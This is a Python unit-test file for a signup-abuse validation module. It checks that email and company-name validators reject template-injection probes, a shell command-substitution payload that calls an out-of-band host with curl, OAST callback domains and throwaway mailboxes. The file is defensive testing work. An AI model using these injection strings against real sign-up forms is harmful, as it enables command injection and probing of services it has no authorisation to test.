from __future__ import annotations

import unittest

from app.services.signup_abuse import (
    SignupValidationError,
    honeypot_triggered,
    is_strict_email,
    looks_like_probe_project_name,
    looks_like_throwaway_mailbox_local,
    safe_notify_fragment,
    validate_company_name,
    validate_public_email,
)


class SignupAbuseTests(unittest.TestCase):
    def test_rejects_ssti_and_shell_payloads(self) -> None:
        bad = [
            "{{7*7}}@euploading.com",
            '"x{{7*7}}"@euploading.com',
            "i21884e4@{{7*7}}.com",
            "$(curl${IFS}http://x.oast.site/e2)@euploading.com",
            "a b@example.com",
            "user@oast.site",
            "user@abc.oast.fun",
            "user@euploading.com",
            "p0m0feh1kuf2@mail2me.co",
            "owner@mail2me.co",
        ]
        for email in bad:
            with self.subTest(email=email):
                self.assertFalse(is_strict_email(email))
                with self.assertRaises(SignupValidationError):
                    validate_public_email(email)

    def test_accepts_normal_business_email(self) -> None:
        email = validate_public_email("Owner.Name+ops@Example-Corp.io")
        self.assertEqual(email, "owner.name+ops@example-corp.io")
        self.assertTrue(is_strict_email("alex.smith@gmail.com"))
        self.assertTrue(is_strict_email("support2024@acme.io"))

    def test_throwaway_mailbox_local(self) -> None:
        self.assertTrue(looks_like_throwaway_mailbox_local("p0m0feh1kuf2"))
        self.assertTrue(looks_like_throwaway_mailbox_local("a1b2c3d4e5f6"))
        self.assertFalse(looks_like_throwaway_mailbox_local("johnsmith"))
        self.assertFalse(looks_like_throwaway_mailbox_local("support2024"))
        self.assertFalse(is_strict_email("p0m0feh1kuf2@example.com"))

    def test_probe_project_names(self) -> None:
        self.assertTrue(looks_like_probe_project_name("BurstCo-V"))
        self.assertTrue(looks_like_probe_project_name("i22190 Co"))
        self.assertTrue(looks_like_probe_project_name("i24099co"))
        self.assertTrue(looks_like_probe_project_name("Beacon Hill Bakery"))
        self.assertTrue(looks_like_probe_project_name("Harborline Freight"))
        self.assertFalse(looks_like_probe_project_name("DE Co"))
        self.assertFalse(looks_like_probe_project_name("Noren Digital"))
        with self.assertRaises(SignupValidationError):
            validate_company_name("BurstCo-M")
        with self.assertRaises(SignupValidationError):
            validate_company_name("Ironwood Coffee Roasters")

    def test_honeypot(self) -> None:
        self.assertFalse(honeypot_triggered({"website": ""}))
        self.assertTrue(honeypot_triggered({"website": "http://evil.test"}))

    def test_safe_notify_redacts_payloads(self) -> None:
        self.assertEqual(safe_notify_fragment("$(curl http://x.oast.site)"), "[redacted]")
        self.assertEqual(safe_notify_fragment("Acme Pay"), "Acme Pay")


if __name__ == "__main__":
    unittest.main()
